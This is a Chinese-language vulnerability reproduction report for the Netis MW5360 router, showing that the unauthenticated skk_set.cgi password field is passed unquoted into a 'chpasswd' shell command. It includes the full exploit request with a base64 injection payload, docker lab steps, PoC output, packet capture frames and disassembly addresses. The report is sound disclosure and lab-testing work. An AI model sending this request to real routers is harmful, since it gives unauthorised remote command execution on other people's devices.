# VULN-mw5360-35-cmdinj-password-chpasswd —— Netis MW5360 V1.0.1.7563 未授权口令字段命令注入（cscripts password.sh chpasswd）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`password.sh` 分支 `call_password`（0x40b4d0）把 MIB 的管理员口令（oid 0x15e）
  不加引号地拼进 `RunSystemCmd("echo root:%s | chpasswd -m", password)`（0x40b5c4，行号
  0x22）。`%s` 没有任何引号/转义，口令里的 `;` 直接断句 —— **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&app=passwd&passwd_set=passwd_set&password=eDtlY2hvJHtJRlN9UlYtZTdhNzJiODFkZGVmZmUzODczMTMzOTdjPi90bXAvcjM1OyM%3D&new_pwd_confirm=eDtlY2hvJHtJRlN9UlYtZTdhNzJiODFkZGVmZmUzODczMTMzOTdjPi90bXAvcjM1OyM%3D&wl_link=0`（password 与 new_pwd_confirm 都是 base64(payload)）
  （与 VULN-mw5360-11 同一个 setter 表项）。`skk_set` → loop_set 把 password 写进 MIB；
  写入成功后分派器发现 `passwd_set` 表项 `h2==NULL` 且 `w3` 非空 → 以 `{w3, NULL}` 调
  `shell_exec`（netis.cgi 0x4196e4..0x419734）→ `/bin/script/password.sh`。
  全程不带 Cookie，`skk_get.cgi?...app=routerState` 返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-35-cmdinj-password-chpasswd.pcap` —— 54 帧，25412 字节，sha256
    `e1319dc9c2452248d28da596bfe23cdae1b7d14adb7ccf88d149f4bd512b293a`，
    本次运行 nonce `RV-e7a72b81ddeffe387313397c`（PCAP 原始字节中出现 3 次）
  - `poc/vuln-mw5360-35-cmdinj-password-chpasswd.py` —— 末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 的默认 MIB 未授权可达性见 VULN-mw5360-11。
- **字段**：`password` 是 64 字节字符串（mib_table：oid 0x15e，type 0x10 base64，
  pMib+0xe1，size 64），表单里是 base64，loop_set 做 Base64decode 后写 MIB。payload
  50 字符，不截断：`x;echo${IFS}RV-e7a72b81ddeffe387313397c>/tmp/r35;#`（`${IFS}` 提供空格）。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `password.sh`（cscripts
  的 ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic
  要求 `e_ident[8]=0`，分派器 `shell_exec("/bin/script/password.sh")` 在本 lab 里以
  exec-format 错误失败。PoC 因此用

      docker exec mw5360_cscr_5 /hostbin/busybox timeout 15 \
          /qemu-mipsel-static /bin/script/password.sh

  直接跑同一个 vendor 脚本。真实设备上这一步由 netis.cgi 自己在同一请求里经 shell_exec
  完成，不需要任何容器操作。
- **和 VULN-mw5360-11 的区别**：VULN-11 是「未授权改口令」的授权问题（把 password 设成
  正常口令、验证 login.cgi 能登进去，口令只被当数据）。本条申报的是同一个字段在
  `/bin/script/password.sh` 里被拼进 shell 命令串导致的命令注入：口令里带 `;` 即执行。
  两者的入口相同（skk_set.cgi 的 passwd_set 表项），但漏洞点（sink）、影响（命令执行 vs
  单纯改口令）不同。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_cscr_5 $IMG`，`docker port mw5360_cscr_5 80/tcp`
  → 宿主端口 56540；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用 `docker exec mw5360_cscr_5 /hostbin/busybox sh -c "cat /tmp/r35"`
  读容器内标记文件（lab 观测手段）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_cscr_5 "$IMG"
PORT=$(docker port mw5360_cscr_5 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-35-cmdinj-password-chpasswd.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-35-cmdinj-password-chpasswd.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-35-cmdinj-password-chpasswd \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-35-cmdinj-password-chpasswd.pcap`，54 帧，25412 字节
- sha256：`e1319dc9c2452248d28da596bfe23cdae1b7d14adb7ccf88d149f4bd512b293a`
- nonce：`RV-e7a72b81ddeffe387313397c`，PCAP 原始字节出现 3 次（3 个请求的 `X-Repro-Nonce`
  头；payload 在请求体里是 base64，不含 nonce 明文）
- 请求/响应帧（`tshark -r ... -d tcp.port==56540,http -Y http`）：

```
frame  5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState -> frame 23 200
frame 32  POST /cgi-bin/skk_set.cgi  body=...passwd_set=passwd_set&password=Q29udHJvbFBhc3MxMjM0NQ%3D%3D
             （base64("ControlPass12345")，new_pwd_confirm 同值）                 -> frame 37 200
frame 46  POST /cgi-bin/skk_set.cgi  body=...passwd_set=passwd_set&password=
             eDtlY2hvJHtJRlN9UlYtZTdhNzJiODFkZGVmZmUzODczMTMzOTdjPi90bXAvcjM1OyM%3D
             （base64 解码 = x;echo${IFS}RV-e7a72b81ddeffe387313397c>/tmp/r35;#）    -> frame 51 200
```

- 3 个请求全部带 `X-Repro-Nonce: RV-e7a72b81ddeffe387313397c`；整段会话没有 `Cookie:` 头

### 5.2 PoC 输出（本次抓包 run，同 nonce）

```
[PASS] baseline: marker does not contain this run's nonce: marker=/tmp/r35 content=''
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign password -> SUCCESS, password.sh writes no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] control: payload stored in MIB but password.sh not run -> no nonce: HTTP 200 body='["SUCCESS"]' marker=''
password.sh output tail: '/bin/script/password.sh= \nChanged Username and Password ...........\n'
[PASS] trigger: password.sh ran the injected command - marker contains the nonce: marker=/tmp/r35 content='RV-e7a72b81ddeffe387313397c'
REPRO_VERDICT: PASS ...
```

### 5.3 关键响应 / 产物

- frame 37 / 51 的响应 body 均为 `["SUCCESS"]`
- 触发后容器内 `/tmp/r35` 内容精确等于本次 nonce `RV-e7a72b81ddeffe387313397c`
- 对照（benign 口令 `ControlPass12345`）跑 password.sh 时输出
  `chpasswd: password for 'root' changed`，说明 `echo root:%s | chpasswd -m` 是该脚本的正常
  业务行；payload 里注入 `;` 之后同一行变成先 `echo root:x` 再 `echo${IFS}RV-e7a72b81ddeffe387313397c>/tmp/r35`，
  `chpasswd` 不再被执行。

### 5.4 静态依据

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表 0x43b290（8 字节表项 {name, fn}）：第 29 项 `password.sh` → 0x40b4d0
  （`call_password`）
- `call_password`（0x40b4d0）：
  - 0x40b53c `apmib_get(0x15d, $fp+0x20)` —— username（type 0x10 base64，32 字节）
  - 0x40b550 `apmib_get(0x15e, $fp+0x60)` —— password（type 0x10 base64，64 字节）
  - 0x40b5a0..0x40b5a4 `sw $fp+0x60, 0x10($sp)` —— 第 5 个参数 = password
  - 0x40b5c4 `RunSystemCmd(0x423ec4 = "echo root:%s | chpasswd -m", 0x423e80 "password.c",
    0x423f88 "call_password", 0x22, password)` —— **%s 没有引号**
  - 同函数还有 `echo "root::0:0:root:/:/bin/sh" > /var/passwd`(0x423e50)、
    `echo "nobody:x:0:0:nobody:/:/dev/null" >> /var/passwd`(0x423e8c)、group、chmod 等
    RunSystemCmd
- `/bin/netis.cgi.mips`（基址 0x400000）：
  - setter 表 `CGI_SET_FUNC_MAP` 0x43b2a0，20 字节表项 {name, h1, h2, w3, w4}；第 52 项
    = {name 0x42825c "passwd_set", h1=0, h2=0, w3=0x43d5bc, w4=0}。
  - 0x43d5bc 是 libapmib `ex_password` 的 COPY relocation（dynsym ex_password，值 0x4d154，
    size 24，char[24] = "/bin/script/password.sh"）。
  - 分派器：loop_set（0x41653c）成功后，`h2` 为空且 `w3` 非空 → 在 0x419724 把 w3 存入
    `$fp+0x3c`，0x419728 置 0，0x419730 `a0 = $fp+0x3c` → 0x419734 `jal shell_exec`
    （`{w3, NULL}` 的 argv 数组）。
  - `loop_set`（0x41653c / 子函数 0x41552c）对表单字段 `password` 做 base64 解码写入
    oid 0x15e（pMib+0xe1，size 64）。
- libapmib `mib_table`（0x49bcc 起）：0x15d username type 0x10 size 32；0x15e password
  type 0x10 size 64。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/r35` | 不含本次 nonce | 空（文件不存在） |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | password=`ControlPass12345` → SUCCESS → 跑 password.sh | 无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 对照 2 | password=payload → SUCCESS，不跑 password.sh | 无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 触发 | 跑 password.sh（qemu 直接调用） | `/tmp/r35` == 本次 nonce | `RV-e7a72b81ddeffe387313397c` |

判定：同时满足「对照不落 nonce + 触发后 `/tmp/r35` 精确等于本次 nonce + PCAP 含本次 nonce」
→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **触发步骤在 lab 由 PoC 代跑 vendor 脚本**（binfmt 限制，见 §2）；真机上由 netis.cgi 的
  `shell_exec` 在同一请求内完成。
- **口令长度上限**：`password` 字段 64 字节，payload 50 字符；更长的命令要拆多步或用
  `${IFS}` 省字节，未测。
- **未测认证态**：只验证了默认 MIB 下的未授权请求。
- **未测口令被写入后对后续 login 的影响**（该口令在登录语义下已不是有效口令）——
  VULN-mw5360-11 已覆盖「能登录」的方向，本条的触发口令不用于登录。
- **未穷举 cscripts 其它 subcommand**（ddns/samba/qos 等）。
- **未测 MIB 持久化**（apmib 保存到 flash）对重启后的影响。

## 8. 参考

- 静态工具：`agents/cscr/cs_dis.py`、`cxref.py`、`dumprange.py`（capstone）
- 同固件其他交付：`REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同一入口的授权问题）、
  `REPORT-VULN-mw5360-34-cmdinj-ntpservip.md`、
  `REPORT-VULN-mw5360-36-cmdinj-devicename-hostname.md`（本轮另两条 cscripts 注入）
